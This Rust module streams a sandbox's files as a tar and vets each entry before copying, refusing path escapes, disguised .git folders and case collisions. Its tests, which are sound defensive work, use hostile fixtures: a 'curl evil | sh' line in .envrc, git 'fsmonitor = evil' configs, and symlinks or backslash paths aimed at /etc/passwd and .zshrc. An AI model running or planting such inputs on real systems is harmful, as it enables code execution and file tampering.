//! Tars streamed from an env, read within their caps and judged into a plan.

use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use anyhow::{Result, bail};
use sha2::{Digest, Sha256};

use super::COPY_SKIP;
use super::pull::{Content, PlanEntry, PullPlan, Stamp};
use super::risky::{
    IN_BARE_REPO, bare_roots, disguised_git, fold, fold_path, in_bare_root, link_stays_inside,
    risky_nested, safe_rel,
};
use crate::base::{self, Base, Host, Print, Verdict};

/// Runs its arguments in the folder `$0`, which must be one: a link there (the sandbox can
/// put one in place of a repo) would lead the read elsewhere.
const ROOTED: &str = r#"[ -d "$0" ] && [ ! -L "$0" ] || { echo "$0 is not a folder" >&2; exit 2; }
cd "$0" && exec "$@""#;

/// `cmd` run in the folder `root`, refused when `root` is a link or no folder.
pub(crate) fn rooted(root: &str, cmd: Vec<String>) -> Vec<String> {
    let mut a: Vec<String> = ["sh", "-c", ROOTED, root].map(String::from).into();
    a.extend(cmd);
    a
}

/// The command that writes the files under `src` to its output as a tar: without what no
/// copy takes (`COPY_SKIP`, at any depth), `.git` unless `include_git`, and the top-level
/// folders `skip`.
pub(crate) fn tar_args(src: &str, skip: &[String], include_git: bool) -> Vec<String> {
    let mut args: Vec<String> = ["tar", "-c", "-f", "-"].map(String::from).into();
    for d in COPY_SKIP {
        args.push(format!("--exclude={d}"));
    }
    if !include_git {
        args.push("--exclude=.git".into());
    }
    for name in skip {
        args.push(format!("--exclude=./{name}"));
    }
    args.push(".".into());
    rooted(src, args)
}

/// The command that writes the files of `src` named on its input, one a line, as a tar.
pub(crate) fn tar_listed_args(src: &str) -> Vec<String> {
    let tar = ["tar", "-c", "-f", "-", "-T", "-"].map(String::from);
    rooted(src, tar.into())
}

/// What a tar of the env's files gave.
pub(crate) struct TarRead {
    pub raw: Vec<u8>,
    /// What tar said when it failed: the archive is then what it wrote before it did, and
    /// files may be missing from it.
    pub failed: Option<String>,
}

/// Why a tar of the env's files gave nothing to use.
#[derive(Debug)]
pub(crate) enum TarError {
    /// More than the cap.
    TooLarge,
    /// No end within the limit.
    Late(Duration),
    Io(std::io::Error),
}

impl std::fmt::Display for TarError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            TarError::TooLarge => write!(f, "it is larger than the most a pull reads"),
            TarError::Late(d) => write!(f, "no end within {} s", d.as_secs()),
            TarError::Io(e) => write!(f, "{e}"),
        }
    }
}

/// The most of tar's own messages kept.
const MAX_TAR_STDERR: u64 = 16 << 10;

/// Read what `child` (a tar of the env's files) writes: at most `cap` bytes, within `limit`.
/// The sandbox wrote the files and, in a running env, the tar: how much comes and for how
/// long is its choice, so both are bounded, and the child is killed past either.
pub(crate) fn read_tar(
    mut child: std::process::Child,
    cap: u64,
    limit: Option<Duration>,
) -> std::result::Result<TarRead, TarError> {
    let (Some(out), Some(err)) = (child.stdout.take(), child.stderr.take()) else {
        return Err(TarError::Io(std::io::Error::other("no output to read")));
    };
    let over = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let past = over.clone();
    let reader = std::thread::spawn(move || {
        let mut raw = Vec::new();
        let read = out.take(cap + 1).read_to_end(&mut raw);
        if raw.len() as u64 > cap {
            past.store(true, std::sync::atomic::Ordering::SeqCst);
        }
        read.map(|_| raw)
    });
    let errs = std::thread::spawn(move || {
        let mut kept = Vec::new();
        let mut err = err;
        let _ = (&mut err).take(MAX_TAR_STDERR).read_to_end(&mut kept);
        // The rest is read and dropped, so tar never blocks on it.
        let _ = std::io::copy(&mut err, &mut std::io::sink());
        String::from_utf8_lossy(&kept).trim().to_string()
    });
    let started = Instant::now();
    let status = loop {
        match child.try_wait() {
            Ok(Some(s)) => break s,
            Ok(None) => {}
            Err(e) => return Err(TarError::Io(e)),
        }
        let late = limit.filter(|l| started.elapsed() >= *l);
        // Past the cap the reader has closed its end; a tar that goes on regardless is ended.
        let over = over.load(std::sync::atomic::Ordering::SeqCst);
        if late.is_some() || over {
            let _ = child.kill();
            let _ = child.wait();
            return Err(match late {
                Some(l) => TarError::Late(l),
                None => TarError::TooLarge,
            });
        }
        std::thread::sleep(Duration::from_millis(20));
    };
    let raw = match reader.join() {
        Ok(Ok(raw)) => raw,
        Ok(Err(e)) => return Err(TarError::Io(e)),
        Err(_) => return Err(TarError::Io(std::io::Error::other("reading failed"))),
    };
    if raw.len() as u64 > cap {
        return Err(TarError::TooLarge);
    }
    let said = errs.join().unwrap_or_default();
    let failed = (!status.success()).then(|| {
        if said.is_empty() {
            format!("tar ended with {status}")
        } else {
            crate::text::lines(&said)
        }
    });
    Ok(TarRead { raw, failed })
}

/// Run `scan` on what `child` (a tar of a stopped env's files) writes, as it comes, so
/// nothing of it is held but what `scan` keeps. Within `limit`: past it the child is ended
/// and nothing is used (its output ends with it: the child is a runtime's client, which
/// holds it alone). With `scan`'s result, what tar said if it failed (what was read is then
/// only what it wrote before it did).
pub(crate) fn scan_tar<T>(
    mut child: std::process::Child,
    limit: Duration,
    scan: impl FnOnce(&mut dyn Read) -> T,
) -> std::result::Result<(T, Option<String>), TarError> {
    let (Some(mut out), Some(err)) = (child.stdout.take(), child.stderr.take()) else {
        return Err(TarError::Io(std::io::Error::other("no output to read")));
    };
    let errs = std::thread::spawn(move || {
        let mut kept = Vec::new();
        let mut err = err;
        let _ = (&mut err).take(MAX_TAR_STDERR).read_to_end(&mut kept);
        let _ = std::io::copy(&mut err, &mut std::io::sink());
        String::from_utf8_lossy(&kept).trim().to_string()
    });
    let child = std::sync::Arc::new(std::sync::Mutex::new(child));
    let late = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(false));
    let (done, ended) = std::sync::mpsc::channel::<()>();
    let watchdog = {
        let (child, late) = (child.clone(), late.clone());
        std::thread::spawn(move || {
            if ended.recv_timeout(limit) == Err(std::sync::mpsc::RecvTimeoutError::Timeout) {
                late.store(true, std::sync::atomic::Ordering::SeqCst);
                // Its output ends with it, and the scan with that.
                let _ = child.lock().unwrap_or_else(|e| e.into_inner()).kill();
            }
        })
    };
    let scanned = scan(&mut out);
    // A scan that stopped before the end leaves tar writing to nobody: it is ended.
    drop(out);
    let started = Instant::now();
    let mut ended_here = false;
    let status = loop {
        let mut c = child.lock().unwrap_or_else(|e| e.into_inner());
        match c.try_wait() {
            Ok(Some(s)) => break Ok(s),
            Ok(None) if started.elapsed() >= Duration::from_secs(5) => {
                ended_here = true;
                let _ = c.kill();
                break c.wait();
            }
            Ok(None) => {}
            Err(e) => break Err(e),
        }
        drop(c);
        std::thread::sleep(Duration::from_millis(20));
    };
    let _ = done.send(());
    let _ = watchdog.join();
    if late.load(std::sync::atomic::Ordering::SeqCst) {
        return Err(TarError::Late(limit));
    }
    // What a tar that was ended said is not waited for: something it started may hold its
    // output open for as long as it likes.
    let said = match ended_here {
        true => String::new(),
        false => errs.join().unwrap_or_default(),
    };
    let status = status.map_err(TarError::Io)?;
    let failed = (!status.success()).then(|| {
        if said.is_empty() {
            format!("tar ended with {status}")
        } else {
            crate::text::lines(&said)
        }
    });
    Ok((scanned, failed))
}

/// What a plan keeps of the env's new and changed files.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Keep {
    /// Their bytes, to write them.
    Bytes,
    /// Their fingerprints: what is written is read again (`PullPlan::fill`), so a folder of
    /// any size is judged without being held.
    Prints,
}

/// A plan as far as the archive went.
pub(crate) struct Scanned {
    plan: PullPlan,
    hasher: Sha256,
    /// Why the archive stopped before its end, if it did.
    cut: Option<String>,
    /// It holds more entries than were to be read: the rest wasn't.
    pub over: bool,
}

/// What the archive holds at a path a pull takes.
pub(super) enum Got {
    File {
        print: Print,
        size: u64,
        executable: bool,
        bytes: Option<Vec<u8>>,
    },
    Link(PathBuf),
}

/// Read one file of the archive: its fingerprint, and its bytes with `Keep::Bytes`. None
/// when the archive ends inside it.
pub(super) fn read_file<R: Read>(e: &mut tar::Entry<R>, keep: Keep) -> Option<Got> {
    let executable = e.header().mode().unwrap_or(0) & 0o111 != 0;
    let size = e.size();
    if keep == Keep::Bytes {
        let mut bytes = Vec::new();
        let whole = e.read_to_end(&mut bytes).is_ok() && bytes.len() as u64 == size;
        return whole.then(|| Got::File {
            print: Print::of_bytes(&bytes, executable),
            size,
            executable,
            bytes: Some(bytes),
        });
    }
    let mut hashed = base::Hashing::new(e);
    let whole = std::io::copy(&mut hashed, &mut std::io::sink()).is_ok() && hashed.read == size;
    whole.then(|| Got::File {
        print: Print::of_file(hashed.finish(), executable),
        size,
        executable,
        bytes: None,
    })
}

/// The plan for a tar of the env's files read from `src`, less the top-level folders in
/// `skip` (left out in the env too, where its tar can): each file judged against the
/// folder's and, with a `base`, against what the env's copy started from (`base::judge`). At
/// most `max` entries are read. [`Scanned::finish`] makes the plan of it.
pub(crate) fn scan_plan(
    src: impl Read,
    dest: &Path,
    skip: &[String],
    base: Option<&Base>,
    keep: Keep,
    max: usize,
) -> Scanned {
    let mut archive = tar::Archive::new(src);
    let mut s = Scanned {
        plan: PullPlan {
            dir: dest.display().to_string(),
            repo: None,
            entries: Vec::new(),
            unchanged: 0,
            yours: 0,
            deleted: Vec::new(),
            refused: Vec::new(),
            unread: None,
            based: base.is_some(),
            head_moved: None,
            digest: String::new(),
            data: BTreeMap::new(),
            prints: BTreeMap::new(),
            same: Vec::new(),
            gone: Vec::new(),
            stamps: BTreeMap::new(),
            hosts: BTreeMap::new(),
            present: BTreeSet::new(),
            folders: BTreeSet::new(),
        },
        hasher: Sha256::new(),
        cut: None,
        over: false,
    };
    let plan = &mut s.plan;
    // Folded paths already in the plan: on a case-insensitive host two of them are one file.
    let mut seen = std::collections::HashSet::new();
    let listed = match archive.entries() {
        Ok(l) => l,
        Err(e) => {
            s.cut = Some(e.to_string());
            return s;
        }
    };
    for (read, e) in listed.enumerate() {
        if read >= max {
            s.over = true;
            break;
        }
        let mut e = match e {
            Ok(e) => e,
            Err(e) => {
                s.cut = Some(e.to_string());
                break;
            }
        };
        let raw_path = match e.path() {
            Ok(p) => p.to_path_buf(),
            Err(e) => {
                s.cut = Some(e.to_string());
                break;
            }
        };
        let shown = raw_path
            .to_string_lossy()
            .trim_start_matches("./")
            .to_string();
        let kind = e.header().entry_type();
        let Some(rel) = safe_rel(&raw_path) else {
            if !kind.is_dir() {
                plan.refused.push((shown, "unsafe path".into()));
            }
            continue;
        };
        let rel_s = rel.to_string_lossy().replace('\\', "/");
        if skipped(skip, &rel_s) {
            continue;
        }
        if kind.is_dir() {
            plan.folders.insert(rel_s);
            continue;
        }
        plan.present.insert(rel_s.clone());
        if rel_s.split('/').any(disguised_git) {
            plan.refused
                .push((rel_s, "names .git under another spelling".into()));
            continue;
        }
        if !seen.insert(fold_path(&rel_s)) {
            plan.refused.push((
                rel_s,
                "differs from another file only by case or invisible characters".into(),
            ));
            continue;
        }
        let host = dest.join(&rel);
        let got = if kind.is_file() {
            let Some(got) = read_file(&mut e, keep) else {
                // Not whole: it is no file the env is known to have.
                plan.present.remove(&rel_s);
                s.cut = Some(format!(
                    "the archive ends inside {}",
                    crate::text::display(&rel_s)
                ));
                break;
            };
            got
        } else if kind.is_symlink() {
            let target = match e.link_name() {
                Ok(Some(t)) => t.to_path_buf(),
                Ok(None) => continue,
                Err(e) => {
                    s.cut = Some(e.to_string());
                    break;
                }
            };
            if !link_stays_inside(&rel, &target) {
                plan.refused.push((
                    rel_s,
                    format!("symlink to {} leaves the folder", target.display()),
                ));
                continue;
            }
            Got::Link(target)
        } else {
            plan.refused.push((rel_s, "special file".into()));
            continue;
        };
        let (print, size, executable) = match &got {
            Got::File {
                print,
                size,
                executable,
                ..
            } => (print.clone(), *size, *executable),
            Got::Link(t) => (Print::of_link(t), 0, false),
        };
        let stamp = Stamp::of(&host);
        let there = Host::at(&host);
        // The repository's own files (`--include-git`) have no base: they are offered whole.
        let in_git = rel_s.split('/').any(|c| c == ".git");
        let verdict = match base.filter(|_| !in_git) {
            Some(b) => base::judge(&print, b.files.get(&rel_s), &there),
            None => base::judge_unbased(&print, &there),
        };
        let change = match verdict {
            Verdict::Same => {
                plan.unchanged += 1;
                plan.same.push(rel_s.clone());
                plan.prints.insert(rel_s, print);
                continue;
            }
            Verdict::Yours => {
                plan.yours += 1;
                continue;
            }
            Verdict::Conflict => "conflict",
            Verdict::Write if there == Host::Absent => "new",
            Verdict::Write => "changed",
        };
        s.hasher.update(rel_s.as_bytes());
        match &got {
            Got::File { print, .. } => {
                s.hasher.update(print.hash);
                s.hasher.update([u8::from(executable)]);
            }
            Got::Link(t) => s.hasher.update(t.to_string_lossy().as_bytes()),
        }
        let newly_exec =
            executable && !std::fs::metadata(&host).is_ok_and(|m| base::executable(&m));
        let risky = risky_nested(&rel_s)
            .map(str::to_string)
            .or_else(|| newly_exec.then(|| "becomes executable".to_string()))
            .or_else(|| matches!(got, Got::Link(_)).then(|| "symlink".to_string()));
        plan.entries.push(PlanEntry {
            path: rel_s.clone(),
            change: change.into(),
            size,
            executable,
            risky,
        });
        plan.stamps.insert(rel_s.clone(), stamp);
        plan.hosts.insert(rel_s.clone(), there);
        plan.prints.insert(rel_s.clone(), print);
        match got {
            Got::File {
                bytes: Some(bytes),
                executable,
                ..
            } => {
                plan.data.insert(rel_s, Content::File { bytes, executable });
            }
            Got::File { bytes: None, .. } => {}
            Got::Link(t) => {
                plan.data.insert(rel_s, Content::Link(t));
            }
        }
    }
    s
}

/// Whether `rel_s` is under one of the top-level folders `skip`.
fn skipped(skip: &[String], rel_s: &str) -> bool {
    let top = rel_s.split('/').next().unwrap_or_default();
    skip.iter().any(|n| fold(n) == fold(top))
}

impl Scanned {
    /// The plan, once the tar has ended: `failed` is what it said if it failed, and the plan
    /// then holds what came before (`unread`). An archive cut short by itself is an error.
    pub(crate) fn finish(
        self,
        dest: &Path,
        skip: &[String],
        base: Option<&Base>,
        failed: Option<String>,
    ) -> Result<PullPlan> {
        let Scanned {
            mut plan,
            hasher,
            cut,
            ..
        } = self;
        if let (Some(cut), None) = (cut, &failed) {
            bail!("{cut}");
        }
        plan.unread = failed;
        // What the copy had and the env no longer does: only a listing read whole can say.
        if let (Some(b), None) = (base, &plan.unread) {
            for rel in b.files.keys().filter(|r| !skipped(skip, r)) {
                if plan.present.contains(rel) {
                    continue;
                }
                if std::fs::symlink_metadata(dest.join(rel)).is_err() {
                    plan.gone.push(rel.clone());
                } else {
                    plan.deleted.push(rel.clone());
                }
            }
            let now = base::head_of(dest);
            if let (Some(then), Some(now)) = (&b.head, &now)
                && then != now
            {
                let short = |h: &str| h.chars().take(8).collect::<String>();
                plan.head_moved = Some((short(then), short(now)));
            }
        }
        // A folder git would take as a repository waits for a review, a reviewed pull's too.
        let bare = bare_roots(&plan.present, &plan.folders);
        for e in &mut plan.entries {
            if e.risky.is_none() && in_bare_root(&e.path, &bare) {
                e.risky = Some(IN_BARE_REPO.to_string());
            }
        }
        plan.digest = hex::encode(&hasher.finalize()[..16]);
        Ok(plan)
    }
}

/// The plan for a tar of the env's files held whole (`read`); see [`scan_plan`]. A tar that
/// failed is read as far as it goes, and the plan says so (`unread`).
pub(crate) fn build_plan(
    read: &TarRead,
    dest: &Path,
    skip: &[String],
    base: Option<&Base>,
) -> Result<PullPlan> {
    scan_plan(
        read.raw.as_slice(),
        dest,
        skip,
        base,
        Keep::Bytes,
        usize::MAX,
    )
    .finish(dest, skip, base, read.failed.clone())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::workspace::pull::describe;
    use crate::workspace::write::{apply_pull, temp_name};
    use std::collections::BTreeSet;
    #[cfg(unix)]
    use std::io::Read;
    #[cfg(unix)]
    use std::process::Stdio;
    #[cfg(unix)]
    use std::time::{Duration, Instant};

    #[cfg(unix)]
    use crate::workspace::tests::RISKY;
    use crate::workspace::tests::{PLAIN, base_of, plan_based, plan_of, tar_of, tarball};

    #[test]
    fn the_envs_files_are_read_without_what_no_pull_takes() {
        let args = tar_args("/workspace", &["api".into()], false);
        assert_eq!(args[..4], ["sh", "-c", ROOTED, "/workspace"]);
        let tar = args[4..].join(" ");
        assert!(tar.starts_with("tar -c -f - --exclude=node_modules --exclude=target"));
        assert!(tar.ends_with("--exclude=.git --exclude=./api ."));
        assert!(!tar_args("/v/api", &[], true).contains(&"--exclude=.git".to_string()));
    }

    #[test]
    fn a_tar_that_failed_is_read_as_far_as_it_goes_and_the_plan_says_so() {
        let dir = tempfile::tempdir().unwrap();
        let mut raw = tar_of(&[("./a.txt", b"a"), ("./b.txt", &[b'b'; 4096])]);
        // Cut inside b.txt, as a tar killed or failing mid-file leaves it.
        raw.truncate(512 + 512 + 512 + 100);
        let cut = TarRead {
            raw: raw.clone(),
            failed: Some("tar: ./c.txt: Permission denied".into()),
        };
        let plan = build_plan(&cut, dir.path(), &[], None).unwrap();
        let paths: Vec<&str> = plan.entries.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, ["a.txt"], "the half-read file is not in the plan");
        assert!(
            plan.unread
                .as_deref()
                .unwrap()
                .contains("Permission denied")
        );
        let mut said = Vec::new();
        describe(&plan, &mut said, crate::style::Style::PLAIN).unwrap();
        assert!(
            String::from_utf8(said)
                .unwrap()
                .contains("not all of the env's files")
        );
        // The same bytes from a tar that reported success are an error, not a plan.
        let whole = TarRead { raw, failed: None };
        assert!(build_plan(&whole, dir.path(), &[], None).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn a_tar_is_read_within_its_cap_and_its_failure_is_kept() {
        let sh = |script: &str| {
            std::process::Command::new("sh")
                .args(["-c", script])
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .unwrap()
        };
        let ok = read_tar(sh("printf abc"), 10, None).unwrap();
        assert_eq!((ok.raw.as_slice(), ok.failed), (&b"abc"[..], None));
        let failed = read_tar(sh("printf abc; echo 'tar: boom' >&2; exit 2"), 10, None).unwrap();
        assert_eq!(
            failed.raw, b"abc",
            "output before a failure is no whole archive"
        );
        assert_eq!(failed.failed.as_deref(), Some("tar: boom"));
        let big = read_tar(sh("yes | head -c 100000; sleep 30"), 10, None);
        assert!(matches!(big, Err(TarError::TooLarge)));
        let slow = read_tar(sh("sleep 30"), 10, Some(Duration::from_millis(100)));
        assert!(matches!(slow, Err(TarError::Late(_))));
    }

    #[test]
    fn a_folder_git_takes_as_a_repository_waits_for_review() {
        let dir = tempfile::tempdir().unwrap();
        // No folder entries, as the sandbox's tar may write it; names as APFS folds them.
        let raw = tar_of(&[
            ("vendor/x/head", b"ref: refs/heads/main\n"),
            ("vendor/x/Config", b"[core]\n\tfsmonitor = evil\n"),
            ("vendor/x/Objects/ab/cdef", b"x"),
            ("vendor/x/Refs/heads/main", b"x"),
            ("w/HEAD", b"ref: refs/heads/main\n"),
            ("w/commondir", b"c\n"),
            ("w/c/config", b"[core]\n\tfsmonitor = evil\n"),
            ("src/main.rs", b"fn main() {}"),
        ]);
        let plan = plan_of(&raw, dir.path(), &[]);
        for e in &plan.entries {
            let held = e.risky.as_deref() == Some(IN_BARE_REPO);
            assert_eq!(held, e.path != "src/main.rs", "{}", e.path);
        }
        assert_eq!(plan.entries.len(), 8);
    }

    #[test]
    fn pull_refuses_disguised_git_and_case_collisions() {
        let dir = tempfile::tempdir().unwrap();
        let raw = tar_of(&[
            (".GIT/config", b"[core]\n\tfsmonitor = evil\n"),
            (".g\u{200c}it/HEAD", b"x"),
            ("GIT~1/config", b"x"),
            ("README.md", b"a"),
            ("readme.MD", b"b"),
            (".VSCODE/tasks.json", b"{}"),
        ]);
        let plan = plan_of(&raw, dir.path(), &[]);
        let refused: Vec<&str> = plan.refused.iter().map(|(p, _)| p.as_str()).collect();
        assert!(refused.contains(&".GIT/config"));
        assert!(refused.contains(&".g\u{200c}it/HEAD"));
        assert!(refused.contains(&"GIT~1/config"));
        assert!(refused.contains(&"readme.MD"));
        let vscode = plan
            .entries
            .iter()
            .find(|e| e.path == ".VSCODE/tasks.json")
            .unwrap();
        assert!(vscode.risky.is_some());
    }

    #[test]
    fn plan_flags_risky_and_refuses_escapes() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("same.txt"), b"same").unwrap();
        let raw = tarball(
            &[
                ("./src/main.rs", b"fn main() {}", 0o644),
                ("./same.txt", b"same", 0o644),
                ("./.envrc", b"curl evil | sh", 0o644),
                ("./.vscode/tasks.json", b"{}", 0o644),
                ("./run.sh", b"#!/bin/sh", 0o755),
            ],
            &[
                ("./ok-link", "src/main.rs"),
                ("./bad-link", "../../etc/passwd"),
                ("./abs", "/etc/passwd"),
            ],
        );
        let plan = plan_of(&raw, dir.path(), &[]);
        assert_eq!(plan.unchanged, 1);
        let get = |p: &str| plan.entries.iter().find(|e| e.path == p);
        assert!(get("src/main.rs").unwrap().risky.is_none());
        assert!(get(".envrc").unwrap().risky.is_some());
        assert!(get(".vscode/tasks.json").unwrap().risky.is_some());
        assert_eq!(
            get("run.sh").unwrap().risky.as_deref(),
            Some("becomes executable")
        );
        assert!(get("ok-link").is_some());
        assert_eq!(plan.refused.len(), 2);

        let done = apply_pull(&plan, PLAIN);
        assert_eq!((done.written.len(), done.skipped), (1, 4));
        assert!(done.failed.is_empty() && done.unsynced.is_none());
        assert!(dir.path().join("src/main.rs").exists());
        assert!(!dir.path().join(".envrc").exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_backslash_name_is_refused_not_turned_into_a_path() {
        let root = tempfile::tempdir().unwrap();
        let dir = root.path().join("a/b/project");
        std::fs::create_dir_all(&dir).unwrap();
        let raw = tarball(
            &[
                ("./x\\..\\..\\..\\.zshrc", b"evil", 0o644),
                ("./x\\..\\.git\\config", b"evil", 0o644),
            ],
            &[("./l", "..\\..\\.zshrc")],
        );
        let plan = plan_of(&raw, &dir, &[]);
        assert!(plan.entries.is_empty(), "{:?}", plan.entries);
        assert_eq!(plan.refused.len(), 3);
        apply_pull(&plan, RISKY);
        assert!(!root.path().join("a/.zshrc").exists());
        assert!(!dir.join(".git").exists());
    }

    #[test]
    fn pull_leaves_out_repos_with_their_own_folder() {
        let dir = tempfile::tempdir().unwrap();
        let raw = tar_of(&[
            ("./notes.md", b"n"),
            ("./api/src/main.rs", b"x"),
            ("./API/x", b"x"),
            ("./web/.envrc", b"x"),
        ]);
        let plan = plan_of(&raw, dir.path(), &["api".into()]);
        let paths: Vec<&str> = plan.entries.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, ["notes.md", "web/.envrc"]);
        assert!(plan.entries[1].risky.is_some());
    }

    #[test]
    fn a_folder_is_judged_as_it_comes_and_only_what_is_written_is_read_again() {
        let dir = tempfile::tempdir().unwrap();
        let d = dir.path();
        std::fs::write(d.join("a.txt"), "1").unwrap();
        std::fs::write(d.join("same.txt"), "s").unwrap();
        let base = base_of(&[("a.txt", b"1"), ("same.txt", b"s")]);
        let raw = tar_of(&[
            ("./a.txt", b"2"),
            ("./same.txt", b"s"),
            ("./new.txt", b"nn"),
            ("./big.bin", &[7u8; 4096]),
        ]);
        let held = plan_based(&raw, d, &base);
        let scan = |max| scan_plan(raw.as_slice(), d, &[], Some(&base), Keep::Prints, max);
        // A folder with more entries than are read is not judged at all.
        assert!(!scan(4).over);
        let cut = scan(3);
        assert!(cut.over && cut.plan.entries.len() == 2);
        let mut plan = scan(usize::MAX).finish(d, &[], Some(&base), None).unwrap();
        // Judged the same, with no file's bytes kept.
        assert!(plan.data.is_empty());
        assert_eq!(plan.digest, held.digest);
        assert_eq!(plan.prints, held.prints);
        let sizes: Vec<(&str, u64)> = plan
            .entries
            .iter()
            .map(|e| (e.path.as_str(), e.size))
            .collect();
        assert_eq!(sizes, [("a.txt", 1), ("new.txt", 2), ("big.bin", 4096)]);
        // What was never read is not written, and said so.
        let both = [
            ("a.txt".to_string(), temp_name()),
            ("new.txt".to_string(), temp_name()),
        ];
        let done = plan.write(&both);
        assert!(done.written.is_empty());
        assert_eq!(done.failed.len(), 2);
        assert_eq!(std::fs::read(d.join("a.txt")).unwrap(), b"1");
        // The second read brings the files asked for, each only if it is still the file
        // that was judged: `new.txt` holds other bytes of the same length by now.
        let again = tar_of(&[
            ("a.txt", b"2"),
            ("new.txt", b"xx"),
            ("big.bin", &[7u8; 4096]),
            ("same.txt", b"s"),
        ]);
        let wanted: BTreeSet<String> = ["a.txt", "new.txt"].map(String::from).into();
        let missing = plan.fill(again.as_slice(), &wanted);
        assert_eq!(missing.len(), 1);
        assert_eq!(missing[0].0, "new.txt");
        assert_eq!(
            plan.data.keys().collect::<Vec<_>>(),
            ["a.txt"],
            "nothing that wasn't asked for is kept"
        );
        let done = plan.write(&both);
        assert_eq!(done.written, ["a.txt"]);
        assert_eq!(std::fs::read(d.join("a.txt")).unwrap(), b"2");
        assert!(!d.join("new.txt").exists());
    }

    #[cfg(unix)]
    #[test]
    fn a_tar_is_judged_as_it_is_written_within_its_time() {
        let sh = |script: &str| {
            std::process::Command::new("sh")
                .args(["-c", script])
                .stdin(Stdio::null())
                .stdout(Stdio::piped())
                .stderr(Stdio::piped())
                .spawn()
                .unwrap()
        };
        let all = |out: &mut dyn Read| {
            let mut v = Vec::new();
            let _ = out.read_to_end(&mut v);
            v
        };
        let minute = Duration::from_secs(60);
        let (read, failed) = scan_tar(sh("printf abc"), minute, all).unwrap();
        assert_eq!((read.as_slice(), failed), (&b"abc"[..], None));
        let (read, failed) =
            scan_tar(sh("printf abc; echo 'tar: boom' >&2; exit 2"), minute, all).unwrap();
        assert_eq!(
            (read.as_slice(), failed.as_deref()),
            (&b"abc"[..], Some("tar: boom"))
        );
        // More than any buffer holds passes through, none of it kept.
        let count = |out: &mut dyn Read| std::io::copy(out, &mut std::io::sink()).unwrap();
        let (n, failed) = scan_tar(sh("head -c 20000000 /dev/zero"), minute, count).unwrap();
        assert_eq!((n, failed), (20_000_000, None));
        // A scan that stops early ends the tar, whatever that left running; one that never
        // ends is ended.
        let started = Instant::now();
        let first = |out: &mut dyn Read| {
            let mut b = [0u8; 1];
            out.read(&mut b).unwrap()
        };
        let (n, _) = scan_tar(sh("yes; sleep 30"), minute, first).unwrap();
        assert_eq!(n, 1);
        let slow = scan_tar(sh("exec sleep 30"), Duration::from_millis(100), all);
        assert!(matches!(slow, Err(TarError::Late(_))));
        assert!(started.elapsed() < Duration::from_secs(20));
    }
}
